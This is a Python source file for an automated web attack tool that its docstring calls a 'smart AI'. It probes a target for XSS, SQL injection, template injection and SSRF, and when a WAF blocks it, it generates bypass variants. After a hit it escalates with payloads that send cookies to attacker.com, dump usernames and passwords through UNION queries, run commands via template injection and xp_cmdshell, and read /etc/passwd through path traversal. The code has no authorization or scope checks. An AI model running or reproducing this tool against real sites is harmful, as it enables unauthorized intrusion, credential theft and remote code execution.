import requests
import time
import re
import json
import os
import random
from typing import Dict, List, Any, Tuple
from urllib.parse import urlparse, urljoin, quote
from collections import defaultdict


class AdaptiveLearner:
    """Adaptive Learning Engine — learns from FAILURES and adapts.
    
    This is what separates a smart AI from a dumb scanner:
    
    Dumb scanner: Send payload -> blocked -> move on
    Smart AI:     Send payload -> blocked -> WHY blocked? -> generate bypass -> try again -> repeat
    
    The AI learns:
    1. WHAT works on this target
    2. WHAT doesn't work (and WHY)
    3. HOW to bypass defenses
    4. WHAT to try next
    """

    def __init__(self, timeout=15):
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        
        # Memory
        self.successful = []  # What worked
        self.failed = []      # What didn't work (and why)
        self.blocked = []     # What was blocked (and how)
        self.learned = []     # What we learned from failures
        self.strategies = {}  # Per-target strategies
        
    def adaptive_scan(self, url: str, max_iterations: int = 10) -> Dict:
        """Main adaptive loop — keeps trying until success or exhaustion."""
        print(f"\n  [ADAPTIVE] Starting adaptive scan of {url}")
        print(f"  [ADAPTIVE] Will iterate up to {max_iterations} times")
        
        start = time.time()
        findings = []
        iteration = 0
        
        # Get baseline
        try:
            baseline = self.session.get(url, timeout=self.timeout)
            baseline_body = baseline.text
            baseline_len = len(baseline_body)
            baseline_status = baseline.status_code
        except Exception as e:
            return {'url': url, 'error': str(e)}
        
        # Detect defenses
        defenses = self._detect_defenses(url, baseline)
        print(f"  [ADAPTIVE] Defenses detected: {defenses}")
        
        # Initial payload set
        payloads = self._get_initial_payloads(url, baseline_body)
        
        while iteration < max_iterations:
            iteration += 1
            print(f"\n  [ITERATION {iteration}] Testing {len(payloads)} payloads...")
            
            new_findings = []
            new_failures = []
            
            for payload_info in payloads:
                result = self._test_payload(url, payload_info, baseline_body, baseline_len)
                
                if result['success']:
                    # SUCCESS! Record it
                    self.successful.append(result)
                    new_findings.append(result)
                    print(f"    [SUCCESS] {result['detail']}")
                    
                    # Learn from success
                    self._learn_from_success(url, payload_info, result)
                    
                elif result['blocked']:
                    # BLOCKED! Analyze why and adapt
                    self.blocked.append(result)
                    print(f"    [BLOCKED] {result['detail']}")
                    
                    # LEARN from the block
                    adaptation = self._analyze_failure(url, payload_info, result, defenses)
                    if adaptation:
                        self.learned.append(adaptation)
                        new_failures.append((payload_info, result, adaptation))
                    
                else:
                    # FAILED (not blocked, just didn't work)
                    self.failed.append(result)
            
            findings.extend(new_findings)
            
            # If we found something, dig deeper
            if new_findings:
                print(f"  [ITERATION {iteration}] Found {len(new_findings)}! Digging deeper...")
                deeper_payloads = self._generate_deeper_payloads(url, new_findings)
                payloads.extend(deeper_payloads)
            
            # If blocked, generate bypass payloads
            if new_failures:
                print(f"  [ITERATION {iteration}] {len(new_failures)} blocked. Generating bypasses...")
                bypass_payloads = self._generate_bypass_payloads(url, new_failures, defenses)
                payloads.extend(bypass_payloads)
            
            # If nothing new, try different approach
            if not new_findings and not new_failures:
                print(f"  [ITERATION {iteration}] No new results. Trying different approach...")
                new_approach = self._try_different_approach(url, iteration)
                payloads.extend(new_approach)
            
            # Deduplicate payloads
            seen = set()
            unique_payloads = []
            for p in payloads:
                key = str(p.get('payload', ''))[:50]
                if key not in seen:
                    seen.add(key)
                    unique_payloads.append(p)
            payloads = unique_payloads[:100]  # Keep top 100
            
            if not payloads:
                print(f"  [ITERATION {iteration}] No more payloads to try.")
                break
            
            time.sleep(0.5)
        
        elapsed = time.time() - start
        
        print(f"\n  ADAPTIVE SCAN COMPLETE")
        print(f"    Iterations: {iteration}")
        print(f"    Findings: {len(findings)}")
        print(f"    Successful: {len(self.successful)}")
        print(f"    Failed: {len(self.failed)}")
        print(f"    Blocked: {len(self.blocked)}")
        print(f"    Learned: {len(self.learned)}")
        print(f"    Time: {elapsed:.0f}s")
        
        return {
            'url': url,
            'findings': findings,
            'successful': self.successful,
            'failed_count': len(self.failed),
            'blocked_count': len(self.blocked),
            'learned_count': len(self.learned),
            'iterations': iteration,
            'defenses': defenses,
            'time': elapsed,
        }

    def _detect_defenses(self, url: str, baseline) -> Dict:
        """Detect what defenses are in place."""
        defenses = {'waf': None, 'rate_limit': False, 'encoding': None, 'filtering': []}
        
        headers = {k.lower(): v for k, v in baseline.headers.items()}
        
        # WAF detection
        waf_signatures = {
            'Cloudflare': ['cf-ray', 'cf-cache-status'],
            'AWS WAF': ['x-amzn-requestid'],
            'Akamai': ['x-akamai'],
            'Imperva': ['x-iinfo'],
            'ModSecurity': ['mod_security'],
            'Sucuri': ['x-sucuri-id'],
        }
        
        for waf_name, sigs in waf_signatures.items():
            for sig in sigs:
                if sig in headers:
                    defenses['waf'] = waf_name
                    break
        
        # Rate limiting
        if 'x-ratelimit' in headers or 'retry-after' in headers:
            defenses['rate_limit'] = True
        
        # Test encoding by sending test payloads
        test_payloads = [
            ('<script>alert(1)</script>', 'html'),
            ("' OR '1'='1", 'sql'),
            ('{{7*7}}', 'template'),
        ]
        
        for payload, ptype in test_payloads:
            try:
                resp = self.session.get(f"{url}?test={payload}", timeout=self.timeout)
                if payload in resp.text:
                    defenses['encoding'] = 'none'  # Payload reflected as-is
                elif quote(payload) in resp.text:
                    defenses['encoding'] = 'url_encode'
                elif payload.replace('<', '&lt;') in resp.text:
                    defenses['encoding'] = 'html_encode'
                elif resp.status_code in [403, 406, 503]:
                    defenses['filtering'].append(ptype)
            except:
                pass
            time.sleep(0.2)
        
        return defenses

    def _get_initial_payloads(self, url: str, body: str) -> List[Dict]:
        """Get initial payloads based on target analysis."""
        payloads = []
        
        # XSS payloads
        xss_payloads = [
            {'payload': '<script>alert(1)</script>', 'type': 'xss', 'name': 'basic'},
            {'payload': '<img src=x onerror=alert(1)>', 'type': 'xss', 'name': 'img'},
            {'payload': '<svg/onload=alert(1)>', 'type': 'xss', 'name': 'svg'},
            {'payload': '<details open ontoggle=alert(1)>', 'type': 'xss', 'name': 'details'},
            {'payload': '<iframe src=javascript:alert(1)>', 'type': 'xss', 'name': 'iframe'},
        ]
        
        # SQLi payloads
        sqli_payloads = [
            {"payload": "' OR '1'='1", 'type': 'sqli', 'name': 'basic'},
            {"payload": "' UNION SELECT NULL--", 'type': 'sqli', 'name': 'union'},
            {"payload": "' AND SLEEP(5)--", 'type': 'sqli', 'name': 'blind'},
            {"payload": "admin'--", 'type': 'sqli', 'name': 'auth_bypass'},
        ]
        
        # SSTI payloads
        ssti_payloads = [
            {'payload': '{{7*77777}}', 'type': 'ssti', 'name': 'jinja', 'expect': '54444329'},
            {'payload': '${7*77777}', 'type': 'ssti', 'name': 'freemarker', 'expect': '54444329'},
            {'payload': '<%= 7*77777 %>', 'type': 'ssti', 'name': 'erb', 'expect': '54444329'},
        ]
        
        # SSRF payloads
        ssrf_payloads = [
            {'payload': 'http://169.254.169.254/latest/meta-data/', 'type': 'ssrf', 'name': 'aws'},
            {'payload': 'http://127.0.0.1', 'type': 'ssrf', 'name': 'localhost'},
        ]
        
        payloads.extend(xss_payloads)
        payloads.extend(sqli_payloads)
        payloads.extend(ssti_payloads)
        payloads.extend(ssrf_payloads)
        
        return payloads

    def _test_payload(self, url: str, payload_info: Dict, baseline_body: str, baseline_len: int) -> Dict:
        """Test a single payload against the target."""
        payload = payload_info.get('payload', '')
        ptype = payload_info.get('type', 'unknown')
        
        try:
            # Test on common parameters
            params = ['q', 'id', 'search', 'name', 'page', 'input', 'data', 'value']
            
            for param in params[:3]:
                parsed = urlparse(url)
                base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                test_url = f"{base}?{param}={payload}"
                
                start = time.time()
                resp = self.session.get(test_url, timeout=self.timeout * 2)
                elapsed = time.time() - start
                
                body = resp.text
                
                # Check for success indicators
                success = False
                detail = ''
                confidence = 0
                
                # SSTI unique marker
                if ptype == 'ssti' and '54444329' in body and '54444329' not in baseline_body:
                    success = True
                    detail = f'SSTI CONFIRMED: {payload} in ?{param}'
                    confidence = 0.99
                
                # XSS reflection
                elif ptype == 'xss' and payload in body and payload not in baseline_body:
                    success = True
                    detail = f'XSS CONFIRMED: reflected in ?{param}'
                    confidence = 0.9
                
                # SQLi error
                elif ptype == 'sqli':
                    for err in ['sql syntax', 'mysql_', 'postgresql', 'ORA-', 'sqlite']:
                        if err.lower() in body.lower() and err.lower() not in baseline_body.lower():
                            success = True
                            detail = f'SQLi CONFIRMED: {err} in ?{param}'
                            confidence = 0.9
                            break
                
                # SSRF
                elif ptype == 'ssrf':
                    for indicator in ['ami-', 'instance-id', 'AccessKeyId']:
                        if indicator in body and indicator not in baseline_body:
                            success = True
                            detail = f'SSRF CONFIRMED: cloud metadata in ?{param}'
                            confidence = 0.95
                            break
                
                # Blocked detection
                blocked = resp.status_code in [403, 406, 503]
                
                if success or blocked:
                    return {
                        'success': success,
                        'blocked': blocked,
                        'type': ptype,
                        'payload': payload,
                        'param': param,
                        'detail': detail or f'Blocked with {ptype} payload',
                        'confidence': confidence,
                        'status': resp.status_code,
                        'size': len(body),
                        'baseline_size': baseline_len,
                        'size_diff': len(body) - baseline_len,
                        'response_time': elapsed,
                        'url': test_url,
                    }
                
                # Check for size change (anomaly)
                if abs(len(body) - baseline_len) > 500:
                    return {
                        'success': False,
                        'blocked': False,
                        'type': ptype,
                        'payload': payload,
                        'param': param,
                        'detail': f'Response changed: {baseline_len} -> {len(body)} bytes',
                        'confidence': 0.5,
                        'status': resp.status_code,
                        'size': len(body),
                        'baseline_size': baseline_len,
                        'size_diff': len(body) - baseline_len,
                        'response_time': elapsed,
                        'url': test_url,
                        'anomaly': True,
                    }
                
                time.sleep(0.1)
            
            # No success, no block
            return {'success': False, 'blocked': False, 'type': ptype, 'payload': payload, 'detail': 'No effect'}
            
        except Exception as e:
            return {'success': False, 'blocked': False, 'type': ptype, 'payload': payload, 'detail': str(e)}

    def _learn_from_success(self, url: str, payload_info: Dict, result: Dict):
        """Learn from a successful attack."""
        self.learned.append({
            'lesson': f"{payload_info['type']} works on this target",
            'payload': payload_info['payload'],
            'param': result.get('param', ''),
            'confidence': result.get('confidence', 0),
            'url': url,
        })

    def _analyze_failure(self, url: str, payload_info: Dict, result: Dict, defenses: Dict) -> Dict:
        """Analyze WHY a payload failed and what to try next."""
        ptype = payload_info.get('type', '')
        payload = payload_info.get('payload', '')
        
        analysis = {
            'original_payload': payload,
            'failure_reason': '',
            'bypass_strategy': '',
            'new_payloads': [],
        }
        
        # WAF blocking
        if defenses.get('waf'):
            waf = defenses['waf']
            analysis['failure_reason'] = f'Blocked by {waf}'
            
            if waf == 'Cloudflare':
                analysis['bypass_strategy'] = 'Try encoding, fragmentation, case manipulation'
                analysis['new_payloads'] = [
                    payload.replace('<', '%3C').replace('>', '%3E'),
                    payload.replace(' ', '\t'),
                    ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(payload)),
                ]
            elif waf == 'ModSecurity':
                analysis['bypass_strategy'] = 'Try comment bypass, encoding'
                analysis['new_payloads'] = [
                    payload.replace(' ', '/**/'),
                    payload.replace("'", "\\'"),
                ]
        
        # Encoding blocking
        elif defenses.get('encoding') == 'html_encode':
            analysis['failure_reason'] = 'HTML encoding applied'
            analysis['bypass_strategy'] = 'Use JavaScript encoding or attribute injection'
            analysis['new_payloads'] = [
                f'"><img src=x onerror=alert(1)>',
                "';alert(1)//",
            ]
        
        # Filtering
        elif ptype in defenses.get('filtering', []):
            analysis['failure_reason'] = f'{ptype} payloads filtered'
            analysis['bypass_strategy'] = 'Use alternative payload variants'
            
            if ptype == 'html':
                analysis['new_payloads'] = [
                    '<svg/onload=alert(1)>',
                    '<details open ontoggle=alert(1)>',
                    '<math><mi//xlink:href="data:x,<script>alert(1)</script>">',
                ]
        
        # Generic failure
        else:
            analysis['failure_reason'] = 'Payload did not trigger vulnerability'
            analysis['bypass_strategy'] = 'Try different parameter or payload variant'
        
        return analysis

    def _generate_deeper_payloads(self, url: str, findings: List[Dict]) -> List[Dict]:
        """Generate deeper payloads based on successful findings."""
        deeper = []
        
        for finding in findings:
            ftype = finding.get('type', '')
            
            if ftype == 'xss':
                # Escalate XSS
                deeper.extend([
                    {'payload': '<script>document.location="https://attacker.com/steal?c="+document.cookie</script>', 'type': 'xss', 'name': 'cookie_theft'},
                    {'payload': '<script>fetch("https://attacker.com/steal",{method:"POST",body:document.cookie})</script>', 'type': 'xss', 'name': 'exfil'},
                ])
            
            elif ftype == 'sqli':
                # Escalate SQLi
                deeper.extend([
                    {"payload": "' UNION SELECT username,password FROM users--", 'type': 'sqli', 'name': 'dump_users'},
                    {"payload": "' UNION SELECT table_name FROM information_schema.tables--", 'type': 'sqli', 'name': 'enum_tables'},
                ])
            
            elif ftype == 'ssti':
                # Escalate SSTI
                deeper.extend([
                    {'payload': '{{config.items()}}', 'type': 'ssti', 'name': 'config_dump'},
                    {'payload': '{{lipsum.__globals__["os"].popen("id").read()}}', 'type': 'ssti', 'name': 'rce'},
                ])
        
        return deeper

    def _generate_bypass_payloads(self, url: str, failures: List[Tuple], defenses: Dict) -> List[Dict]:
        """Generate bypass payloads based on what was blocked."""
        bypasses = []
        
        for payload_info, result, adaptation in failures:
            ptype = payload_info.get('type', '')
            original = payload_info.get('payload', '')
            
            # Generate encoding variants
            bypasses.extend([
                {'payload': quote(original), 'type': ptype, 'name': 'url_encoded'},
                {'payload': quote(quote(original)), 'type': ptype, 'name': 'double_encoded'},
                {'payload': original.replace('<', '&lt;').replace('>', '&gt;'), 'type': ptype, 'name': 'html_encoded'},
            ])
            
            # Generate case variants
            bypasses.extend([
                {'payload': original.upper(), 'type': ptype, 'name': 'upper'},
                {'payload': ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(original)), 'type': ptype, 'name': 'mixed_case'},
            ])
            
            # Generate comment/whitespace variants
            if ' ' in original:
                bypasses.extend([
                    {'payload': original.replace(' ', '/**/'), 'type': ptype, 'name': 'comment'},
                    {'payload': original.replace(' ', '\t'), 'type': ptype, 'name': 'tab'},
                    {'payload': original.replace(' ', '\n'), 'type': ptype, 'name': 'newline'},
                ])
            
            # Generate alternative payloads for the same vuln type
            if ptype == 'xss':
                alternatives = [
                    '<math><mi//xlink:href="data:x,<script>alert(1)</script>">',
                    '<svg/onload=alert(1)>',
                    'javascript:alert(1)',
                    '-alert(1)-',
                    'constructor.constructor("alert(1)")()',
                ]
                for alt in alternatives:
                    bypasses.append({'payload': alt, 'type': 'xss', 'name': 'alternative'})
            
            elif ptype == 'sqli':
                alternatives = [
                    "' /*!UNION*/ /*!SELECT*/ NULL--",
                    "' %55NION %53ELECT NULL--",
                    "1' ORDER BY 1--",
                    "' OR 1=1 LIMIT 1--",
                    "'; EXEC xp_cmdshell('whoami')--",
                ]
                for alt in alternatives:
                    bypasses.append({'payload': alt, 'type': 'sqli', 'name': 'alternative'})
            
            elif ptype == 'ssti':
                alternatives = [
                    '{%import os%}{{os.popen("id").read()}}',
                    '<%= system("id") %>',
                    '#set($x = "")' + '.getClass().forName("java.lang.Runtime").getRuntime().exec("id")',
                ]
                for alt in alternatives:
                    bypasses.append({'payload': alt, 'type': 'ssti', 'name': 'alternative'})
        
        return bypasses

    def _try_different_approach(self, url: str, iteration: int) -> List[Dict]:
        """When nothing works, try completely different approach."""
        approaches = []
        
        # Try different parameters
        if iteration == 3:
            approaches.extend([
                {'payload': 'admin', 'type': 'param_test', 'name': 'admin_param'},
                {'payload': 'test', 'type': 'param_test', 'name': 'test_param'},
            ])
        
        # Try header injection
        if iteration == 4:
            approaches.extend([
                {'payload': 'evil.com', 'type': 'header_inject', 'name': 'host_header'},
                {'payload': '127.0.0.1', 'type': 'header_inject', 'name': 'ip_spoof'},
            ])
        
        # Try cookie manipulation
        if iteration == 5:
            approaches.extend([
                {'payload': 'role=admin', 'type': 'cookie', 'name': 'role_admin'},
                {'payload': 'user_id=1', 'type': 'cookie', 'name': 'user_id'},
            ])
        
        # Try HTTP methods
        if iteration == 6:
            approaches.extend([
                {'payload': 'PUT', 'type': 'method', 'name': 'put_method'},
                {'payload': 'DELETE', 'type': 'method', 'name': 'delete_method'},
            ])
        
        # Try URL path manipulation
        if iteration == 7:
            approaches.extend([
                {'payload': '../../../etc/passwd', 'type': 'path_traversal', 'name': 'traversal'},
                {'payload': '/admin', 'type': 'path_probe', 'name': 'admin_path'},
            ])
        
        return approaches

    def get_stats(self) -> Dict:
        return {
            'successful': len(self.successful),
            'failed': len(self.failed),
            'blocked': len(self.blocked),
            'learned': len(self.learned),
        }
